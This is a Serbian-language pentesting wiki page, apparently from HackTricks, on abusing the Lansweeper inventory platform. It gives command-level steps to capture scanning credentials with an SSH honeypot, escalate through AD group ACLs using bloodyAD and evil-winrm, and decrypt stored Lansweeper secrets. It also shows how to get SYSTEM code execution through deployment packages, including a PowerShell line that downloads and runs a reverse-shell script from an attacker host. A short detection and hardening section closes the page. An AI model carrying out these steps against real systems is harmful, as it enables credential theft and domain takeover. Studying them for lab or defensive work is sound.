# <span class="translation-source-anchor" id="lansweeper-abuse-credential-harvesting-secrets-decryption-and-deployment-rce"></span>Zloupotreba Lansweepera: prikupljanje akreditiva, dešifrovanje tajni i RCE putem funkcije Deployment

{{#include ../../banners/hacktricks-training.md}}

Lansweeper je platforma za otkrivanje i inventarisanje IT imovine, koja se obično primenjuje na Windowsu i integriše sa Active Directory-jem. Akreditivi podešeni u Lansweeperu koriste se za autentifikaciju mehanizama za skeniranje na imovini putem protokola kao što su SSH, SMB/WMI i WinRM. Pogrešna podešavanja često omogućavaju:

- Presretanje akreditiva preusmeravanjem cilja skeniranja na host pod kontrolom napadača (mamac)
- Zloupotrebu ACL-ova u AD-u, dostupnih preko grupa povezanih sa Lansweeperom, radi sticanja udaljenog pristupa
- Lokalno dešifrovanje tajni podešenih u Lansweeperu (niske za povezivanje i sačuvanih akreditiva za skeniranje)
- Izvršavanje koda na upravljanim krajnjim tačkama pomoću funkcije Deployment (često sa nalogom SYSTEM)

Ova stranica sažima praktične postupke napadača i komande za zloupotrebu ovih ponašanja tokom angažmana.

## <span class="translation-source-anchor" id="1-harvest-scanning-credentials-via-honeypot-ssh-example"></span>1) Prikupljanje akreditiva za skeniranje pomoću mamca (primer sa SSH-om)

Ideja: napravite cilj skeniranja koji upućuje na vaš host i povežite sa njim postojeće akreditive za skeniranje. Kada se skeniranje pokrene, Lansweeper će pokušati da se autentifikuje tim akreditivima, a vaš mamac će ih zabeležiti.<sup>[[1]](#references)</sup>

Pregled koraka (veb-interfejs):
- Skeniranje → Ciljevi skeniranja → Dodaj cilj skeniranja
  - Tip: Opseg IP adresa (ili jedna IP adresa) = vaša VPN IP adresa
  - Podesite SSH port na vrednost do koje se može doći (npr. 2022 ako je port 22 blokiran)
  - Onemogućite raspored i planirajte ručno pokretanje
- Skeniranje → Akreditivi za skeniranje → proverite da li postoje akreditivi za Linux/SSH; povežite ih sa novim ciljem (po potrebi omogućite sve)
- Kliknite na „Skeniraj sada” na cilju
- Pokrenite SSH mamac i preuzmite pokušano korisničko ime/lozinku

Primer pomoću sshesame:<sup>[[2]](#references)</sup>

```yaml
# sshesame.yaml
server:
  listen_address: 0.0.0.0:2022
```

```bash
# Prefer a current release/container; the package in Debian-derived repositories may be stale
sshesame -config sshesame.yaml

# Or run the maintained container image
docker run --rm -it -p 2022:2022 \
  -v "$PWD/sshesame.yaml:/config.yaml:ro" ghcr.io/jaksi/sshesame
# Expect client banner similar to RebexSSH and cleartext creds
# authentication for user "svc_inventory_lnx" with password "<password>" accepted
# connection with client version "SSH-2.0-RebexSSH_5.0.x" established
```

Proverite prikupljene akreditive pomoću usluga DC-a:

```bash
# SMB/LDAP/WinRM checks (NetExec)
netexec smb   inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec ldap  inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Napomene
- Drugi protokoli nisu isto: SMB/WinRM slušač obično dobija NTLM odgovor na izazov, a ne lozinku u čistom tekstu. Mogućnost probijanja ili prosleđivanja zavisi od ugovorenih zaštita protokola; pogledajte [napade trovanjem mreže i napade prosleđivanjem](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md). Autentifikacija SSH-om pomoću lozinke obično je najjednostavniji slučaj dobijanja lozinke u čistom tekstu.
- SSH autentifikacija javnim ključem otkriva serveru korisničko ime i otisak javnog ključa, **ali ne** privatni ključ niti njegovu lozinku. Akreditive zasnovane na ključu preuzmite sa kompromitovanog Lansweeper servera, umesto da očekujete da će ih mamac otkriti.<sup>[[2]](#references)</sup>
- Mnogi skeneri se prepoznaju po karakterističnim banerima klijenta (npr. RebexSSH) i pokušavaju da izvrše bezopasne komande (uname, whoami itd.).

### <span class="translation-source-anchor" id="credential-selection-order-matters"></span>Redosled izbora akreditiva je važan

Prilikom ponovnog skeniranja, Lansweeper prvo ponovo pokušava da upotrebi akreditive koji su poslednji put bili uspešni za tu imovinu, zatim izričito mapirane akreditive prema podešenom redosledu i, na kraju, globalni akreditiv istog tipa. Zato honeypot koji prihvati prvu autentifikaciju lozinkom obično neće zabeležiti kasnije rezervne akreditive; tokom procene putanje akreditiva koja je odobrena, zabeležite i odbijte pokušaje ako je cilj da se proveri ceo niz rezervnih pokušaja.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="2-ad-acl-abuse-gain-remote-access-by-adding-yourself-to-an-app-admin-group"></span>2) Zloupotreba AD ACL-a: ostvarite udaljeni pristup tako što ćete se dodati u grupu administratora aplikacije

Upotrebite BloodHound da biste nabrojali efektivna prava kompromitovanog naloga. Čest nalaz je grupa specifična za skener ili aplikaciju (npr. „Lansweeper Discovery“) koja ima GenericAll nad privilegovanom grupom (npr. „Lansweeper Admins“). Ako je privilegovana grupa ujedno član grupe „Remote Management Users“, WinRM postaje dostupan čim se dodamo u nju.<sup>[[1]](#references)[[5]](#references)</sup>

Primeri prikupljanja:

```bash
# NetExec collection with LDAP
netexec ldap inventory.sweep.vl -u svc_inventory_lnx -p '<password>' --bloodhound -c All --dns-server <DC_IP>

# RustHound-CE collection (zip for BH CE import)
rusthound-ce --domain sweep.vl -u svc_inventory_lnx -p '<password>' -c All --zip
```

Iskoristite GenericAll nad grupom pomoću alata BloodyAD (Linux):<sup>[[4]](#references)</sup>

```bash
# Add our user into the target group
bloodyAD --host inventory.sweep.vl -d sweep.vl -u svc_inventory_lnx -p '<password>' \
  add groupMember "Lansweeper Admins" svc_inventory_lnx

# Confirm WinRM access if the group grants it
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Zatim otvorite interaktivnu ljusku:

```bash
evil-winrm -i inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Savet: Kerberos operacije zavise od vremena. Ako naiđete na KRB_AP_ERR_SKEW, prvo sinhronizujte vreme sa DC-om:

```bash
sudo ntpdate <dc-fqdn-or-ip>   # or rdate -n <dc-ip>
```

## <span class="translation-source-anchor" id="3-decrypt-lansweeper-configured-secrets-on-the-host"></span>3) Dešifrovanje tajni koje je konfigurisao Lansweeper na hostu

Na Lansweeper serveru, ASP.NET lokacija obično čuva šifrovani nisku za povezivanje i simetrični ključ koji aplikacija koristi. Uz odgovarajući lokalni pristup, možete da dešifrujete nisku za povezivanje sa bazom podataka, a zatim izdvojite sačuvane akreditive za skeniranje.<sup>[[1]](#references)</sup>

Uobičajene lokacije:
- Veb konfiguracija: `C:\Program Files (x86)\Lansweeper\Website\web.config`
  - `<connectionStrings configProtectionProvider="DataProtectionConfigurationProvider">` … `<EncryptedData>…`
- Ključ aplikacije: `C:\Program Files (x86)\Lansweeper\Key\Encryption.txt`

Upotrebite SharpLansweeperDecrypt da automatizujete dešifrovanje i izdvajanje sačuvanih akreditiva. Ako ne navedete argumente, trenutna izvršna datoteka dešifruje `web.config`, povezuje se sa bazom podataka i izdvaja sve konfigurisane akreditive za skeniranje; `-e` podržava i dešifrovanje van mreže/ručno kada su šifrovana vrednost i datoteka ključa već dostupne:<sup>[[3]](#references)</sup>

```powershell
# Automatic: use the default web.config and Encryption.txt locations
.\SharpLansweeperDecrypt.exe

# Manual: decrypt one database value with an explicit key file
.\SharpLansweeperDecrypt.exe -e '<encrypted-base64-value>' `
  -p 'C:\Program Files (x86)\Lansweeper\Key\Encryption.txt'

# The repository also provides LansweeperDecrypt.ps1 when loading .NET tooling is unsuitable
powershell -ExecutionPolicy Bypass -File .\LansweeperDecrypt.ps1
```

Očekivani izlaz obuhvata detalje o povezivanju sa bazom podataka i akreditive za skeniranje u običnom tekstu, kao što su Windows i Linux nalozi koji se koriste u celom okruženju. Ti nalozi često imaju povišena lokalna prava na hostovima u domenu:

```text
Inventory Windows  SWEEP\svc_inventory_win  <StrongPassword!>
Inventory Linux    svc_inventory_lnx        <StrongPassword!>
```

Upotrebite oporavljene Windows akreditive za skeniranje za privilegovani pristup:

```bash
netexec winrm inventory.sweep.vl -u svc_inventory_win -p '<StrongPassword!>'
# Typically local admin on the Lansweeper-managed host; often Administrators on DCs/servers
```

## <span class="translation-source-anchor" id="4-lansweeper-deployment--system-rce"></span>4) Lansweeper Deployment → RCE kao SYSTEM

Kao član grupe „Lansweeper Admins“, u veb-interfejsu su dostupni odeljci Deployment i Configuration. U okviru Deployment → Deployment packages možete da kreirate pakete koji izvršavaju proizvoljne komande na ciljanim uređajima. Lansweeper koristi akreditive za administrativno skeniranje da bi pristupio Task Scheduler-u i `C$` na ciljnom uređaju, a zatim kreira zadatak za primenu. Kada paket koristi režim pokretanja **System Account** , sadržaj se izvršava kao `NT AUTHORITY\SYSTEM`; u drugim režimima pokretanja mogu se koristiti mapirani akreditivi za skeniranje ili trenutno prijavljeni korisnik, zato proverite izabrani režim umesto da pretpostavite da se koristi SYSTEM.<sup>[[1]](#references)[[7]](#references)</sup>

Osnovni koraci:
- Napravite novi paket za primenu koji pokreće jednolinijsku PowerShell ili cmd komandu (obrnuta ljuska, dodavanje korisnika itd.).
- Izaberite željeni uređaj (npr. DC/host na kojem se izvršava Lansweeper) i kliknite na Deploy/Run now.
- Preuzmite svoju ljusku sa privilegijama SYSTEM naloga.

Primeri sadržaja (PowerShell):

```powershell
# Simple test
powershell -nop -w hidden -c "whoami > C:\Windows\Temp\ls_whoami.txt"

# Reverse shell example (adapt to your listener)
powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://<attacker>/rs.ps1')"
```

OPSEC
- Radnje primene su upadljive i ostavljaju zapise u Lansweeper-u i Windows evidencijama događaja. Koristite ih promišljeno.

### <span class="translation-source-anchor" id="deployment-artifacts-and-a-second-credential-exposure-point"></span>Artefakti primene i druga tačka izlaganja akreditiva

Skener upisuje izvršnu datoteku za primenu u `C:\Windows\LSDeployment` preko `C$`. Datoteke paketa se obično čitaju sa lokacije `DefaultPackageShare$`, iza koje stoji `C:\Program Files (x86)\Lansweeper\PackageShare`, ili sa deljenog mesta za pakete specifičnog za IP opseg. Važno je da Lansweeper navodi kako se akreditivi za deljeni direktorijum paketa čuvaju **u reverzibilno šifrovanom obliku u registru svakog računara na koji se primenjuje paket**. Smatrajte kompromitovani upravljani krajnji uređaj mogućom tačkom otkrivanja akreditiva za taj deljeni direktorijum i pregledajte direktorijum za primenu, istoriju zakazanih zadataka i konfigurisane deljene direktorijume paketa prilikom rekonstrukcije aktivnosti Lansweeper-a.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="detection-and-hardening"></span>Otkrivanje i ojačavanje zaštite

- Ograničite ili uklonite anonimno nabrajanje SMB resursa. Pratite RID cikliranje i neuobičajen pristup Lansweeper deljenim resursima.
- Kontrola izlaznog saobraćaja: blokirajte ili strogo ograničite odlazni SSH/SMB/WinRM sa hostova skenera. Upozoravajte na nestandardne portove (npr. 2022) i neuobičajene banere klijenata, poput Rebex-a.
- Zaštitite `Website\\web.config` i `Key\\Encryption.txt`. Čuvajte tajne u spoljnjem trezoru i menjajte ih ako budu izložene. Razmotrite servisne naloge sa minimalnim privilegijama i gMSA gde je to izvodljivo.
- Nadgledanje AD-a: upozoravajte na promene grupa povezanih sa Lansweeper-om (npr. „Lansweeper Admins“, „Remote Management Users“) i na promene ACL-ova kojima se grupama sa privilegijama dodeljuje GenericAll/Write članstvo.
- Proveravajte kreiranje, izmene i izvršavanje Deployment paketa i povezujte nove udaljene zakazane zadatke sa upisima u `C:\Windows\LSDeployment`; upozoravajte na pakete koji pokreću `cmd.exe`/`powershell.exe` ili neočekivane odlazne veze.
- Akreditivima za deljeni direktorijum paketa dodelite samo dozvolu **Read & Execute** i nikada ih nemojte ponovo koristiti za administraciju. Kad god je to praktično, dajte prednost inventarizaciji zasnovanoj na agentima: ako se svi računari skeniraju pomoću agenta, a modul za primenu se ne koristi, Lansweeper ne zahteva čuvanje akreditiva za skeniranje računara.<sup>[[6]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="related-topics"></span>Повезане теме
- [SMB/LSA/SAMR набрајање и циклично пролажeње кроз RID-ове](../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md)
- [Керберос аутентификација и разматрања у вези са одступањем сата](kerberos-authentication.md)
- [Анализа путања у BloodHound-у](bloodhound.md)
- [Употреба WinRM-а и бочно кретање](../lateral-movement/winrm.md)



## <span class="translation-source-anchor" id="references"></span>Literatura
- [1] [HTB: Sweep — злоупотреба скенирања Lansweeper-а, ACL-ова у AD-у и тајни за преузимање контроле над DC-ом (0xdf)](https://0xdf.gitlab.io/2025/08/14/htb-sweep.html)
- [2] [sshesame (SSH медна замка)](https://github.com/jaksi/sshesame)
- [3] [SharpLansweeperDecrypt](https://github.com/Yeeb1/SharpLansweeperDecrypt)
- [4] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [5] [BloodHound CE](https://github.com/SpecterOps/BloodHound)
- [6] [Креирање и мапирање акредитива за скенирање — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/create-and-map-scanning-credentials)
- [7] [Захтеви за примену — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/deployment-requirements)
{{#include ../../banners/hacktricks-training.md}}
